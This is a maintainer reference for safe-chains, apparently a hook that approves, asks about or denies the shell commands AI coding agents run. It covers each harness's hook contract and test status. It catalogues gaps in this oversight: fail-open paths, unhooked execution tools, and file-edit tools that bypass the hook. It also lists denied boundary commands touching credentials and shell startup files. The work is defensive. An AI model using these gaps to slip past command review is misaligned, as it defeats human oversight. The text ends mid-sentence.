# Harness behaviors

A maintainer reference for how each agent harness drives its pre-execution
("PreToolUse") hook: what envelope it sends us, what decision contract it
expects back, what reaches the model, and the per-target quirks that make wiring
easy to get silently wrong. The authoritative wiring lives in `src/targets/*.rs`;
this file is the consolidated picture so we don't have to re-derive it from
scattered comments each time.

When a fact here disagrees with a harness's current docs, the harness wins —
update both the relevant `targets/*.rs` and this file.

## Verification scorecard (single source of truth)

The one place the per-harness status is collected — update it whenever a target is tested or its
support changes, so the status is never re-derived from the scattered sections below. "Verified live"
= driven end-to-end against the running harness; "probe-verified" = confirmed by sending crafted
envelopes to the harness's hook runner; "assumed" = declares a known-shape mirror but not
independently exercised.

| Harness  | Runtime hook | Status | Evidence / note |
|----------|:------------:|--------|-----------------|
| **Claude** | ✅ | ✅ **Verified live** v2.1.358 (2026-12-25); docs checked through v2.1.358 | Live `-p` drive verified payload, `CLAUDE_PROJECT_DIR`, `allow`, `additionalContext` without decision, `ask`, `deny`, and broken JSON fail-open; `--setup` installs `Bash|Monitor` (migrating legacy `Bash`); hook parses `Monitor` shell commands and abstains on WebSocket (`ws`) watches, plus loopback `-p` e2e (`tests/claude_e2e.rs`, v2.1.358, 2026-12-25). See §Claude. |
| **Codex** | ✅ | ✅ **Verified live** CLI 0.180.0 (2026-12-25); docs-checked CLI 0.178.0 (2026-12-22) | Source tag `rust-v0.178.0` plus loopback `codex exec` e2e on v0.180.0 (2026-12-25, `tests/codex_e2e.rs`) verifying `PreToolUse` silence vs `deny`, `PermissionRequest` `decision.behavior:"allow"` on `require_escalated`, `workdir` arriving as top-level `cwd` while the hook process stays in the turn's folder, and unreviewed-hook skipping without `--dangerously-bypass-hook-trust`. When `tool_target_is_remote` is true (0.175+), `cwd` is the host folder so safe-chains leaves the command's folder unknown. See §Codex. |
| **Antigravity (`agy`)** | ✅ | ✅ **Verified live** v1.6.4 (2026-12-25) | On v1.6.4 (2026-12-25) the loopback `agy --no-server -p` e2e (`tests/antigravity_e2e.rs`) showed that `auto_approve` runs the command, `force_ask` is auto-denied headless, and the payload's `cwd` and `workspacePaths` name the project while the hook runs in `~/.gemini/config`. Shown on v1.6.0 only (live drive, 2026-12-18): `auto_approve` also applies to `BypassSandbox: true` and yields to user `deny`/`ask`, `strict` and later hooks; `allow` still prompts; `force_ask` prompts under `auto`, sandbox and Always-Allow but yields under `always-proceed`; hooks fail open on errors. From the docs and changelog, not driven: admin policies, a missing `decision` defaulting to `allow` (v1.5.30+), an absolute `toolCall.args.Cwd` overriding `cwd`, and `run_workflow` (v1.5.9+), a second code-execution tool safe-chains does not hook. See §Antigravity CLI. |
| **Gemini** | (exit codes) | ✅ **Verified live** v0.74.1 (2026-12-26); not claimed in README | A hook `allow` grants nothing: Gemini CLI's own policy still decides, so safe-chains saves no prompt there. Headless default mode drops the shell tool, and no hook runs. Consumer accounts stopped 2026-06-18. See §Gemini. |
| **Qwen** | ✅ | ✅ **Verified live** v0.31.0 (2026-12-25) | `stream-json --approval-mode default` and `-p` verified `^run_shell_command$`, `QWEN_PROJECT_DIR`, `tool_input.directory`, `allow` still prompts (`can_use_tool`, denied in `-p` without `--allowed-tools`), `additionalContext` without decision reaches model `tool` message, exit 2 blocks with stderr while exit 1/missing continue, setup migrates `^Bash$`/`60000` and preserves existing hooks/settings. v0.31.0 also adds `monitor` (`SHELL_TOOL_NAMES`, not matched by `^run_shell_command$`) and `PermissionRequest` (`decision.behavior: "allow"`). See §Qwen. |
| **Droid** | ✅ | ✅ **Verified live** CLI v1.39.0 (`exec`; interactive TUI requires Factory login) (2026-12-25) | Interactive `droid` TUI stops at "Please login with your Factory account" without contacting a custom endpoint; `droid exec` runs BYOK without login and defaults to `permission_mode: "auto-low"`. Silence or `ask` runs `riskLevel: "low"` unchecked, and `PreToolUse` `additionalContext` is dropped, so safe-chains now emits `deny` for gated commands (surfacing `permissionDecisionReason` as `Error: ...`) and emits no `additionalContext`. `allow` bypasses `auto-low` rejection of `riskLevel: "high"`. Exit 2 blocks with stderr; missing/exit 1 fail open unless stdout carries JSON `deny`. See §Droid. |
| **Cursor** | ✅ | ✅ **Verified live** CLI v2026.12.23 (2026-12-25) | Driven non-interactively (`cursor-agent` 2026.12.23-045d656, `-p --trust --force`). Shell keeps `cd` between calls and sends `cwd: ""` unless the model passes `working_directory`. On `beforeShellExecution`, `deny`, exit 2, and non-JSON stopped the command; empty output and exit 1 failed open without `failClosed: true` and blocked with it; `ask` ran under `--force`. `allow` was not re-tested (ignored on v2026.07.16), nor were timeouts or the IDE. See §Cursor. |
| **Copilot** | ✅ | ✅ **Verified live** v1.0.129 (2026-12-25) | Live `-p` drive verified `toolArgs` as JSON object (parser accepts both object and string), `COPILOT_PROJECT_DIR` env var (equals session `cwd` in isolated temp repo subdirs), `allow` runs `mkdir`/`cat /etc/hosts` without prompt, silent gated `touch $HOME` is refused (`Permission denied`), crash/exit 1 fails closed even with `allow` stdout while timeout fails open, and setup merges into `~/.copilot/hooks/safe-chains.json` preserving existing hooks/settings. See §Copilot. |
| **Grok** | ✅ | ✅ **Verified live** v2.0.25 (2026-12-25); ASK for not-yet, DENY for boundaries | Loopback `grok -p` e2e (`tests/grok_e2e.rs`, v2.0.25, public build 1.0.116, 2026-12-25) verified safe `allow`, `NotYet` `ask` overriding `--allow Bash` in `default`, and exit-2 `deny` in `bypassPermissions`. Earlier v1.0.62 (2026-10-21) verified interactive TUI `ask` vs `bypassPermissions`. The installed hook sets `failClosed`. See §Grok. |
| **opencode** | ✅ | ✅ **Verified live** v2.3.0 (2026-12-22); docs checked through v2.6.6 | `opencode --version` is `opencode v2.3.0`. Installs under `$OPENCODE_CONFIG_DIR` > `$XDG_CONFIG_HOME/opencode` > `~/.config/opencode` (skipping relative folder env vars and configs that disable `safe-chains`), hooking `tool.execute.before` and `permission.evaluate`. `tool.execute.before` judges the raw `shell` command first (covering scanner-dropped `cd`/`pushd`/`builtin cd` with redirects), tracks session origin per `sessionID` across shared-service projects, moves, and restarts (`ctx.storage`, `ctx.event.subscribe`, `ctx.session.context`), and sends edit tools (`write`, `edit`, `patch`, and anything else that asks `action:"edit"`) through `safe-chains hook opencode --check-edit`. See §opencode. |

**Real-program tests, 2026-12-25:** Claude Code 2.1.358, Codex CLI 0.180.0, `agy` 1.6.4, Grok 2.0.25, Copilot 1.0.129, Qwen Code 0.31.0, Droid 1.39.0, and opencode 2.3.0 each ran their `tests/*_e2e.rs` against a stand-in model with an empty home folder and no sign-in. Cursor CLI 2026.12.23 was driven live on 2026-12-25; `allow`, timeouts and the IDE were not re-tested (see §Cursor). Gemini CLI 0.74.1 was driven the same way on 2026-12-26 (`tests/gemini_e2e.rs`); it is not claimed as supported.

## The model we rely on

safe-chains is **allowlist-only**; what it EMITS for a given command depends on the
**harness's capabilities** (`docs/design/harness-capability-model.md`):

- **Safe command** → `allow` where the harness grants (Claude; Codex `PermissionRequest`,
  which answers the approval Codex was about to show). Codex `PreToolUse` has no grant, so
  safe-chains stays silent and Codex's own flow runs the command.
- **Gated command** → *silent* where a human still reviews it (Claude's own prompt is the check),
  else **`deny`** where silence would run it and the harness has no `ask` (Codex `PreToolUse`:
  `workspace-write` runs an in-sandbox read with no approval). Exceptions on a deny-harness are
  config-level (a custom command / grant), not per-invocation.

So we *do* actively deny on some harnesses (Codex) — the flip from the old "never deny" is
deliberate and capability-driven; see the design doc + the per-target table below. When
classification reaches its time limit, Claude, Gemini, Qwen, and Copilot receive no approval
(empty stdout, exit 0) and ask as they do for any command safe-chains does not approve.

### Hook input that cannot be read

One function reads the hook's stdin as bytes and classifies it `Empty`, `Unreadable`, or `Text`.
Empty input (no bytes, or only ASCII whitespace) stays silent on harnesses other than Grok (where
empty stdout allows the call, so empty input emits `decision: "deny"` exit 2). An envelope for a
non-shell tool stays silent except on Grok (which refuses unknown or missing `toolName`). Bytes
that are not UTF-8, text that does not parse as the harness's envelope, and unknown events exit 2
with `"safe-chains could not read the hook input"` on stderr (`grok` emits `decision: "deny"` exit
2; Antigravity emits `force_ask` by default or `deny` under `--deny-unapproved` with
`"The request could not be read."`).

A lone `\uD800` escape is ASCII text. It is not unreadable bytes. JSON rejects the unpaired
surrogate, so the whole envelope fails to parse and takes the unparsed-text refusal path.

| Harness | Silence with exit 0 | What safe-chains does on unreadable/unparsed input |
|---|---|---|
| Claude | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Qwen | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Droid | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Copilot | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Cursor | Empty stdin | Exit 2 (including unknown event such as `beforeReadFile`), stderr `"safe-chains could not read the hook input"`. |
| Grok | Never silent on stdin | `decision: "deny"` exit 2 (including empty stdin, foreign tool, missing/wrong `toolInput`). |
| Codex (`PreToolUse` & `PermissionRequest`) | Empty stdin, foreign tool, or unusable `PermissionRequest` workspace | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Gemini | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Antigravity | Empty stdin or foreign tool | `force_ask` normally, `deny` under `--deny-unapproved`, exit 0, reason `"The request could not be read."`. |
| opencode | Empty stdin or foreign tool/action | `effect: "deny"` at exit 0, message `"safe-chains could not read the hook input"` (blocks even under `--auto`). |

### What the hook cannot see, and why it needs re-checking

Every row in this document is about the **shell tool**. safe-chains is a hook on that one tool: it
receives the command string, classifies it, and answers. An agent's own file-editing tools — the
ones that read and write files directly, without a shell — never reach the hook at all.

That bounds every protection here. safe-chains refuses `echo x > ~/.config/safe-chains.toml` and
`echo x > ~/.claude/settings.json` in the shell, and it cannot see either file being rewritten by a
file-edit tool. The pins on those paths are defense against the shell surface, not a guarantee
about the file. Harness file permissions are what cover the rest, and there is no way for a
PreToolUse hook on the shell tool to substitute for them.

**This needs re-checking, not just recording.** The scorecard above dates every claim because
harnesses move, and the thing to watch for is not only a changed decision contract but a NEW TOOL
that runs commands by another route. A harness that grows a "run script" or "execute" tool
alongside its shell tool has grown a surface safe-chains does not cover until it is hooked too.
When re-verifying a harness, list its tools, not just its hook fields.

Two consequences that shape everything else:

- **A hook firing does not pause the world.** PreToolUse runs before the tool,
  but our abstain (or a non-decision context injection) does not block. The
  command proceeds through the normal approval path and, if approved, runs. By
  the time any model-visible note we emit is read, **the command has most likely
  already run.** Feedback we inject must therefore be guidance for *next time*,
  never an instruction to re-run. (See `cst/explain.rs::guidance`.)
- **Context injection must not carry a permission decision.** To surface a note
  to the model while leaving approval to the normal flow, the envelope must omit
  the decision field. Including one (even "ask") overrides the user's allowlist.

## Decision contract per target

The field name and accepted values differ per harness. Getting the field name
wrong fails *silently* — the harness ignores the unknown key and falls back to
its own permissions, so a mis-wired target looks like it "works" (commands still
run) while never actually auto-approving. The field is DECLARED per
target as `HookFormat::decision_pointer` (no default, so a new target must state it) and
`every_target_emits_its_decision_at_the_declared_field` holds every emission to it — including
that the decision does not ALSO appear at another harness's pointer, which is what a copy-pasted
target looks like.

| Target  | Tool / matcher          | Envelope shape                         | Decision field      | Values honored        | Timeout unit |
|---------|-------------------------|----------------------------------------|---------------------|-----------------------|--------------|
| Claude  | `Bash|Monitor` (exact pipe-joined names; a `Bash`-only matcher also fires on `Monitor` shell commands since 2.1.314, where `allow` is ignored) | `{hookSpecificOutput: {...}}` | `permissionDecision`| `allow` / `deny` / `ask` / `defer`. Omit is the normal flow, not `defer` | seconds (command default 600) |
| Codex `PreToolUse` | `Bash` (unified exec is reported as `Bash`); config nests under top-level `hooks` | `{hookSpecificOutput: {...}}` | `permissionDecision`| **deny** (gated); *silent* (safe). Bare `allow` and `ask` fail open (CLI 0.164.0). `allow` + `updatedInput` rewrites | seconds (default 600) |
| Codex `PermissionRequest` | `Bash`; same file, same command; routed on `hook_event_name` | `{hookSpecificOutput: {...}}` | `decision.behavior` | **allow** (safe); *silent* otherwise (Codex's own prompt). `deny` is honored; safe-chains does not emit it | seconds (default 600) |
| Qwen    | code matcher `^run_shell_command$` (regex); exact `Bash` is an alias; tool id `run_shell_command` (sibling `monitor` tool unhooked) | `{hookSpecificOutput: {...}}` | `permissionDecision` | `allow` (does not skip the prompt), **deny**, **ask** (plus `PermissionRequest` `decision.behavior: "allow"` in v0.31.0) | seconds; a command value ≥ 1000 is still read as ms |
| Droid   | `Execute` (regex or exact; optional `commandRegex` on the shell string; `Script`/`WaitForScript` unhooked) | `{hookSpecificOutput: {...}}` | `permissionDecision` | **allow** (bypasses `auto-low` rejection on `riskLevel: "high"`), **deny** (blocks; silence and `ask` execute `riskLevel: "low"` in `auto-low`) | seconds (default 60) |
| Gemini  | `^run_shell_command$` (`BeforeTool`) | `{decision: ...}` | `decision` | **allow** / **deny** (alias `block`). No `ask` in the docs (see §Gemini) | ms (examples use `5000`) |
| agy     | `run_command`           | `{decision, reason}`                   | `decision`          | `allow` (delegates), `auto_approve` (grant), `deny`, `ask`, `force_ask` (one-time prompt), `deny_unless_prior_grant` | seconds (default 30) |
| Cursor  | `beforeShellExecution` (matcher is the command string; safe-chains sets none) | flat object | `permission` | docs: `allow` / `deny` / `ask`. Live v2026.12.23: **deny**, exit 2, and non-JSON block; empty/exit 1 fail open unless `failClosed: true`; `ask` ran under `--force` (`allow` not re-tested; ignored on v2026.07.16) | seconds |
| Copilot | `bash` (self-filter; optional matcher is a full-string regex) | flat object; `toolArgs` is JSON object (v1.0.129) or JSON string | `permissionDecision` | **allow**, **deny**, **ask** (autopilot and the cloud agent deny `ask`; `-p` denies non-allowed calls) | `timeoutSec`, seconds (default 30) |
| Grok    | `Bash` (matches `run_terminal_command`, and `Shell` under the Cursor preset); config nests under `hooks` | camelCase `{toolInput: {command, cwd?}, workspaceRoot, permissionMode}` | top-level `decision`, or `hookSpecificOutput.permissionDecision` when present | **ask** (not-yet, in `default`/`auto`/`plan`, exit 0); **deny** (boundary, or any other mode); `allow` declines to deny. A failed run denies when `failClosed` is set. Exit 0 with empty stdout still allows | seconds (default 5) |
| opencode | `shell`, `write`, `edit`, `patch` (plugin hooks `tool.execute.before` + `permission.evaluate`) | `{tool, action, command, workdir, cwd, root, session_id}` (plugin bridge; no `--root`) | `effect` (plugin invokes `ctx.permission.assert` from `execute.before` on gated calls and mutates `event.effect` + `event.message` in `evaluate`) | **allow** (skips `ask`), **ask** (prompts TUI / rejects `opencode run`; `--auto` approves), **deny** (`--deny-unapproved`, blocks even `--auto`) | plugin 10 s `execFile` |

Notes:
- **Droid**'s shell tool is `Execute`, not `Bash`. A `Bash` matcher never fires.
  See §Droid.
- **Gemini, agy, and Cursor** use `decision` / `permission`, not `permissionDecision`.
  agy's grant value is `auto_approve`. Gemini's hook `allow` is the other value beside `deny`.
- **Copilot** honors `allow`, `deny`, and `ask` on `preToolUse`
  ([hooks reference](https://docs.github.com/en/copilot/reference/hooks-reference)).
  Empty output is the default permission flow. safe-chains emits `allow` for a safe
  command and an empty body for a gated one. A command hook that exits non-zero
  fails closed, including when stdout says `allow`; a timeout fails open. A payload
  safe-chains cannot parse exits 2, which denies the call.

### Grok — docs-checked v1.0.116, 2026-12-22 (last verified live v1.0.62, 2026-10-21)

`grok --version` is `1.0.116 (d45bc0d81417) [stable]`. Local changelog (`~/.grok/CHANGELOG.md`, 1.0.113–1.0.116; the 1.0.112 changelog notes hook load errors in the session and does not change PreToolUse decision fields) and docs (`~/.grok/docs/user-guide/10-hooks.md`, `22-permissions-and-safety.md`, `26-config-reference.md`, `14-headless-mode.md`, `04-slash-commands.md`, `05-configuration.md`) checked on 2026-12-22. Live drive on `1.0.116` failed with HTTP 402 (`Grok Build usage balance exhausted`), so `1.0.62` (driven for the ask/deny split on 2026-10-21) remains the last live verification; the earlier live drive is `v0.2.106`.

- **Config.** Every `~/.grok/hooks/*.json` is loaded. Since 1.0.66 (changelog 2026-10-20, breaking change on `https://x.ai/cli/changelogs/1.0.67.external.md`: an untrusted folder runs only managed hooks, and a headless session treats user hooks as trusted) those global personal hooks wait for folder trust in interactive sessions outside home and filesystem or drive roots (`project .grok/hooks/*.json` still require folder trust / `--trust`), and a headless `grok -p` counts the folder as trusted for them (`10-hooks.md:68`, `:86`). safe-chains writes `~/.grok/hooks/safe-chains.json` as `{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"safe-chains hook grok","timeout":10,"failClosed":true}]}]}}`. A copy that names safe-chains and omits `failClosed` is rewritten. A flat `PreToolUse` key is still the wrong shape (`10-hooks.md:246`). `matcher: "Bash"` matches `Bash` and `run_terminal_command` (`10-hooks.md:342`, `:350`). Under the Cursor preset (`agent_type = "cursor"`) the same matcher matches the tool named `Shell` (`10-hooks.md:352`). `timeout` is seconds. The default is 5 (600 for `Stop`, `SubagentStop`, and `PostToolUse`). `0` keeps the default (`10-hooks.md:272`). Handlers also accept `"failClosed": true` (`fail_closed` or `"onFailure": "block"`), `"if"` (skips non-enforced handlers), and `[[hooks.PreToolUse]]` in `config.toml`/`managed_config.toml`/`requirements.toml`.
- **failClosed.** Added in 1.0.71 (changelog 2026-10-26, `https://x.ai/cli/changelogs/1.0.71.external.md`): a `PreToolUse` or `UserPromptSubmit` handler with `"failClosed": true` (`fail_closed` or `"onFailure": "block"`) denies the tool call, or blocks the prompt, when it times out or crashes. The current field (`10-hooks.md:277`, default `false`) also denies a spawn failure and a reply it could not read (a body starting with `{` that does not parse, or an unknown decision). A parsed reply still decides as usual. Plain non-JSON stdout on exit 0 is still an allow. A successful run that prints nothing allows the call for a hook in `~/.grok/hooks`. The empty-output deny belongs to a Cursor `hooks.json` hook that sets `failClosed` (`10-hooks.md:151`, and the "such a hook" sentence at `:277`). `22-permissions-and-safety.md:506` says a hook used as a security boundary should set it. safe-chains sets it. An envelope or stdin the hook cannot read or cannot place (not JSON, not UTF-8, no tool, no directory, a `toolInput.cwd` that is not a plain absolute directory that exists), and a classification that did not finish, answer `{"decision":"deny","reason":R}` exit 2. R is `safe-chains could not read the hook input` when the envelope cannot be read or placed, and `safe-chains did not approve this, and the command did not run. safe-chains could not classify the command.` when classification did not finish. Parser text and the panic payload are not shown. A blank command and an allowed command the hook declines to grant answer with an explicit deny (`render_abstain`, exit 2), never an empty exit 0, because that empty success allows the call and `failClosed` does not turn it into a deny.
- **Input.** camelCase (`toolInput.command`, `toolName` `run_terminal_command` — matcher groups still receive `run_terminal_command` under the Cursor preset — `cwd`, `workspaceRoot` (also `GROK_WORKSPACE_ROOT` and `CLAUDE_PROJECT_DIR`), `sessionId`, `permissionMode`, `hookEventName` `pre_tool_use`, `hook_event_name` `PreToolUse`, `timestamp`, plus `toolUseId` and `toolInputTruncated`, `10-hooks.md:475`, `:478`, `:779`). `1.0.116` docs also emit top-level snake_case aliases (`session_id`, `permission_mode`, `tool_name`, `tool_input`, `tool_use_id`, etc.) alongside the camelCase keys, and list `acceptEdits` and `dontAsk` in `permissionMode` (`default`, `auto`, `plan`, `acceptEdits`, `dontAsk`, `bypassPermissions`; previously `acceptEdits` and `dontAsk` were documented as not emitted). Config `ui.permission_mode` is `default`, `ask`, `auto`, `always-approve`, or `bypassPermissions`, and `bypassPermissions` means `always-approve` (`26-config-reference.md:818`). The hook field does not use `ask` or `always-approve`. safe-chains asks only when that field is `default`, `auto`, or `plan` (denying `bypassPermissions`, `acceptEdits`, `dontAsk`, missing, or unknown modes). A top-level `command` is never cut; other strings may be, and `toolInputTruncated` is then `true` (`10-hooks.md:503`). safe-chains classifies `toolInput.command`, which that sentence says is never cut, so a `true` flag does not by itself deny. A pure snake_case envelope does not parse, and the hook denies it (exit 2, `decision: deny`).
- **cwd.** On grok's own shell the event `cwd` is the session directory (`10-hooks.md:491`). A shell call keeps its own directory in `toolInput.cwd`. When an external runtime runs the tools, that directory is resolved into the event `cwd` (a relative name joins the session directory; `..` is folded in the text). A directory over 4,096 bytes does not resolve, and the event `cwd` is then the session's while `toolInput` keeps the call's directory. safe-chains uses an absolute `toolInput.cwd` that differs from the event `cwd` as the command's directory (`cwd_declared`), and marks an event `cwd` that differs from `workspaceRoot` as declared too, so a folder outside `workspaceRoot` drops the project root to unknown. A `toolInput.cwd` that is relative, `~`, `file:`, empty, missing, not a directory, has a `.` or `..` component, or has a link anywhere in its path is refused (a deny), never replaced by the event `cwd`: the external runtime folds `..` as text (dropping the name before it, even a link, `10-hooks.md:504`) while the kernel follows the link first, so the hook could judge a different folder from the one the command runs in, and a link re-pointed between the check and the run is closed the same way. A `.git` link to a subfolder is therefore refused too. The event `cwd` and `workspaceRoot` are canonicalised once in `parse_input` (a link in them is followed); an event `cwd` that is missing or does not resolve is refused the same way. `sessionId` is still not a scratchpad key: no layout that embeds it is documented (`docs/design/agent-scratchpad.md`).
- **Decisions.** Unchanged from the 1.0.62 contract (`10-hooks.md:509`). Top-level `decision` or `hookSpecificOutput.permissionDecision`. When both are present, `permissionDecision` wins (`10-hooks.md:517`). Values: `allow`, `deny`, `ask`, `defer` (legacy `approve` and `block` too). The message is `permissionDecisionReason` when set, otherwise `reason`. `allow` declines to deny and does not skip later permission checks. `ask` forces the permission prompt over always-approve, auto mode, a saved grant, and the safe-command list. A client that auto-answers every prompt still approves; in `grok -p --always-approve`, a hook `ask` is refused with stderr and exit 0. An `ask` does not override a policy deny, an auto-mode block, or plan mode. In auto mode the classifier still runs before the prompt and may deny, and it cannot silently approve a call the hook asked about (`10-hooks.md:525`). `dontAsk` turns an `ask` into a denial. An `allow`, `ask`, or `defer` does not lift an exit-2 deny (`10-hooks.md:519`). `defer` is no opinion; `updatedInput` and `additionalContext` beside a `defer` are dropped. `additionalContext` reaches the model in a system reminder after the batch, unless the call is hook-denied or rejected at the prompt, and is clipped at 10,000 characters. Settings-file command and HTTP hooks can ask, defer, and send `additionalContext`. A grok-agent-sdk hook can only allow or deny.
- **Exit codes.** Exit 0 with a parsed reply is that reply. Exit 0 with empty stdout allows. Exit 2 denies, and a `deny` reply's reason replaces stderr (`10-hooks.md:519`, `:578`). Any other non-zero exit fails open unless stdout JSON contains `deny` or `continue: false`, which are honored at any exit code. `failClosed` (`fail_closed` / `"onFailure": "block"`) denies a failed run: a timeout, a crash, a spawn failure, or a reply whose body starts with `{` and does not parse (`10-hooks.md:275`, `:277`). Without it those failures let the call proceed. An explicit deny, a reply past the read limit, or an unusable `updatedInput` blocks (`10-hooks.md:275`, `:395`).
- **Other command surfaces.** On the daemon route, the `Execute` tool runs JS workflows and background cells (`host.run` shell commands inside cells go through the session's rules, hooks, and approval cards); on the shell route, `workflow` runs `.rhai` workflows. Interactive bash-mode (`!`) commands raise no hooks (`PreToolUse` cannot deny them).
- **What safe-chains emits.** ASK for not-yet, DENY for boundaries. The JSON shapes are the same as on 1.0.62.
  A safe command is `{"decision":"allow"}` exit 0. A hook `allow` declines to deny and is not a grant.
  A command safe-chains has not approved yet (no entry or grant applies, a built-in rule refused an option, a level stricter than the default, an unparseable command, a jj snapshot, a read of a place that runs later) in `default`, `auto`, or `plan` exits 0 with `{"decision":"deny","reason":R,"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":R}}`. R is the same text agy's `force_ask` carries. A grok that reads only the top-level field sees a deny. Exit 0, because exit 2 denies whatever the body says (`10-hooks.md:519`).
  A boundary (credentials, raw devices, trust and login files, writes or execs under places that run later, other AI agents, safe-chains' own rule edits), and any command whose words the text alone cannot settle (a `$` expansion, backtick, glob or brace, `~user`, a `cd` or `-C`, a shell, interpreter, `xargs`, `env` or package runner, a path outside the workspace, or a project file that runs later such as `.git` or `.envrc`), read with quotes and backslashes removed across the whole command, and every gated command in `bypassPermissions`, a missing mode, or an unknown mode, is `{"decision":"deny","reason":R}` exit 2. The split is `explain_fix::gate`.
  safe-chains does not emit `defer`. A `defer` would let grok's built-in read-only list run `cat /etc/hosts` or `git diff --output=~/.zshrc` unasked. It does not emit `additionalContext`. `toolName` `Shell` is classified the same way as `run_terminal_command`. Any other named tool, and an envelope that names none, is not a shell tool: the parser returns an error and the hook answers with a deny. The installed matcher is `Bash`, so a tool other than `run_terminal_command` or, under the Cursor preset, `Shell` does not fire the hook (`10-hooks.md:350`, `:352`).
- **Ask, driven on v1.0.62.** In the TUI's normal mode (`default`) an ask prompts, names the hook, and shows the reason; reject cancels the turn. `bypassPermissions` (TUI always-approve, or headless `--always-approve`) is a deny and the command does not run. Headless `default` does not run an ask ("a headless run cannot ask for approval", `14-headless-mode.md:784`). Headless `auto` did not run it on that drive: auto mode's classifier blocked it before a prompt. The 1.0.112 docs say the classifier may deny and cannot silently approve (`10-hooks.md:525`); that path was not re-driven. The 1.0.62 drive also recorded headless `plan`, `dontAsk`, and `acceptEdits` sending `default`. The current hook field is only `default`, `auto`, `plan`, or `bypassPermissions`, and `acceptEdits` / `dontAsk` are not emitted (`10-hooks.md:798`). An ask outranks an allow rule such as `Bash(zzgatetool:*)`. The envelopes and replies are in `tests/fixtures/grok/1.0.62/`, replayed by `tests/grok_fixtures.rs`. Plan mode was not driven in the TUI. Nor was an IDE or desktop client over ACP: the docs say a client that auto-answers every prompt still approves, and only the TUI's always-approve is known to send `bypassPermissions`. If such a client sends `default`, a not-yet command it auto-answers runs; a boundary is still refused.
- **Live drive (v0.2.106, 2026-07).** `cat /etc/hosts` was blocked, the command did not run, and the reason reached the UI and the model. `ls -la` ran. That was before the ask; `cat /etc/hosts` is a not-yet command and prompts.
- **Compat.** `compat.claude.hooks` defaults to on (`05-configuration.md:410`, `:423`), so Grok also loads `~/.claude/settings.json` hooks. The Claude parser cannot read Grok's camelCase envelope and exits 2, which Grok treats as a deny. Set `[compat.claude] hooks = false` to skip that load. `GROK_WORKSPACE_ROOT` keeps the event `cwd` spelling, symlinks unresolved and with no trailing slash; `CLAUDE_PROJECT_DIR` is the workspace root with symlinks resolved when the hooks loaded (`10-hooks.md:840`).
- **Live drive (v1.0.116, 2026-12-22).** Headless `grok -p` driven against a loopback Chat Completions endpoint (`[features] remote_fetch = false`, `[compat.claude] hooks = false`, temporary `HOME`, no account; `tests/grok_e2e.rs`): (1) under `--allow Bash` (`default` mode), safe `mkdir safe-ran` returned `decision: "allow"` exit 0 and ran, while `NotYet` `rmdir --parents notyet-dir` returned `hookSpecificOutput.permissionDecision: "ask"` exit 0 and stopped headless execution despite `--allow Bash`; (2) under `--always-approve` (`bypassPermissions`), `rmdir --parents notyet-dir`, `sh -c 'eval "touch boundary-ran"'`, and `mkdir ../outside-ran` all returned top-level `decision: "deny"` exit 2 and did not run; (3) hook `pwd`, `cwd`, `workspaceRoot`, and `CLAUDE_PROJECT_DIR` all reported the `--cwd` project folder. Compared with v1.0.62 notes: v1.0.116 now includes both camelCase and snake_case aliases (`hookEventName` and `hook_event_name`, `toolInput` and `tool_input`, `toolName` and `tool_name`, `permissionMode` and `permission_mode`, etc.) in the same envelope, and `run_terminal_command` requires a `description` argument. Driven again on 2026-12-25 (v2.0.25, the same public build), with `mkdir ~/outside-ran` as the refused write.

Checked against the grok 1.0.112 docs, 2026-12-18 (nothing was driven on 1.0.112). Last driven live: grok 1.0.62, 2026-10-21 (the ask/deny split).

- **Grok 2.0.25 (2026-12-24).** The model's shell tool is `Shell`, and `Execute` runs a JavaScript cell whose `host.run(command)` starts a shell. Both reach the hook as `run_terminal_command`: a gated command was asked about in `default` and denied in `bypassPermissions`, and did not run. `tests/grok_e2e.rs` drives `Shell`; `Execute` was driven once by a probe that was not kept as a test.

Tested: grok 2.0.25 2026-12-25

### Codex — docs-checked CLI 0.178.0, 2026-12-22

Sources:
[Hooks](https://learn.chatgpt.com/docs/hooks),
[Sandbox](https://learn.chatgpt.com/docs/sandboxing),
[Agent approvals & security](https://learn.chatgpt.com/docs/agent-approvals-security).
The 2026-12-22 pass checked installed `codex-cli 0.178.0` and read tag `rust-v0.178.0` across releases `0.172.0..0.178.0`. `PermissionRequest` input (`permission-request.command.input.schema.json`) and both output schemas are unchanged since `0.172.0`. `PreToolUse` input gained optional fields in `0.175.0` and `0.176.0`/`0.177.0` (see Input). The top-level `cwd` is still `command_input_cwd(cwd, tool_cwd)`: the exec's local `workdir` since `0.166`, and the host turn `cwd` when the command runs remotely (`tool_cwd` is cleared when `tool_target_is_remote == Some(true)` on `PreToolUse`, and `PermissionRequestPayload` clears `tool_cwd = None` for non-local `environment_id` on `PermissionRequest`). The hook process still starts in the turn's folder (`tool_hook_cwd` in `core/src/hook_runtime.rs` and `command.current_dir(cwd)` in `hooks/src/engine/command_runner.rs`). The 2026-07 probe and earlier source passes (`0.164.0`, `0.172.0`) remain covered in tests, and the older payload shapes are still parsed. No paid login or API key was used.

- **Config.** `hooks.json`, or an inline `[hooks]` table, in `~/.codex/` and in a
  trusted project `.codex/`. Plugins can bundle the same file. Layers merge; a
  higher layer does not replace a lower one. The file allows an optional
  `description` and `hooks`. A flat top-level `PreToolUse` is rejected
  (`unknown field PreToolUse`) and the hook never loads. `--setup` writes both
  events under `hooks`, matcher `Bash`, command `safe-chains hook codex`.
  `matcher` is a regex. Empty, `*`, or omitted matches every tool for events
  that honor it. `Bash` matches the shell tool and unified exec
  (`exec_command`), which the payload reports as `Bash`. `apply_patch` also
  matches `Edit` and `Write`, and `tool_name` stays `apply_patch`. `timeout` is
  seconds. The default is 600 (`SessionEnd` and `Interrupt` default to 1 and
  cap at 3). `command` and `mcp_tool` handlers run. `prompt` and `agent`
  handlers are parsed and skipped. `features.hooks` is stable and on by
